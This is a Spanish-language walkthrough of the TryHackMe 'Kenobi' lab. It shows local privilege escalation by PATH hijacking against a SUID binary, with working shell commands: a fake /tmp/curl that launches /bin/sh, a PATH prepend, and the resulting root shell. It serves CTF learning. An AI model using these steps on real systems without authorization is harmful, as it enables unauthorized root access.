# Kenobi — Escalada de Privilegios: PATH Hijacking con SUID

> **Máquina:** TryHackMe — Kenobi  
> **Técnica:** PATH Hijacking  
> **Vulnerabilidad:** Binario SUID con llamadas sin ruta absoluta

---

## ¿Por qué funciona?

El bit **SUID** hace que un binario se ejecute con los privilegios de su dueño (root) sin importar quién lo lance. Si ese binario llama a otros programas por **nombre relativo** (sin ruta absoluta), un atacante puede sustituirlos con versiones maliciosas manipulando el **PATH**.

La combinación **SUID + llamadas sin ruta absoluta** es la vulnerabilidad.

---

## Paso 1 — Encontrar binarios con SUID

```bash
find / -perm -u=s -type f 2>/dev/null
```

Lista todos los binarios con el bit SUID activo. En los resultados aparece `/usr/bin/menu`, que es inusual y vale la pena investigar.

---

## Paso 2 — Inspeccionar qué ejecuta el binario

```bash
strings /usr/bin/menu
```

Revela que el binario llama a `curl`, `uname` e `ifconfig` **sin ruta absoluta** — solo por nombre. Ahí está la vulnerabilidad.

---

## Paso 3 — Crear el binario falso en /tmp

```bash
echo /bin/sh > /tmp/curl
chmod 777 /tmp/curl
```

Se crea un archivo llamado `curl` en `/tmp` cuyo contenido es `/bin/sh`. Al ejecutarse, lanzará una shell. Se le dan permisos de ejecución con `chmod 777`.

---

## Paso 4 — Manipular el PATH

```bash
export PATH=/tmp:$PATH
```

Se agrega `/tmp` al **inicio** del PATH. Cuando el sistema busque `curl`, lo encontrará primero en `/tmp` — antes que el real en `/usr/bin/curl`.

---

## Paso 5 — Ejecutar el binario SUID

```bash
/usr/bin/menu
```

El binario corre como **root** (por el bit SUID) y llama internamente a `curl`. El sistema lo busca en el PATH, encuentra `/tmp/curl` primero y lanza `/bin/sh` con contexto de root.

---

## Resultado

```
# whoami
root
```

---

## Resumen visual

```
/usr/bin/menu (SUID root)
        │
        └──llama a── curl  (sin ruta absoluta)
                        │
              PATH=/tmp:$PATH
                        │
               /tmp/curl → /bin/sh
                        │
                   🐚 shell como root
```

---

## Tags

#tryhackme #linux #privesc #suid #path-hijacking #kenobi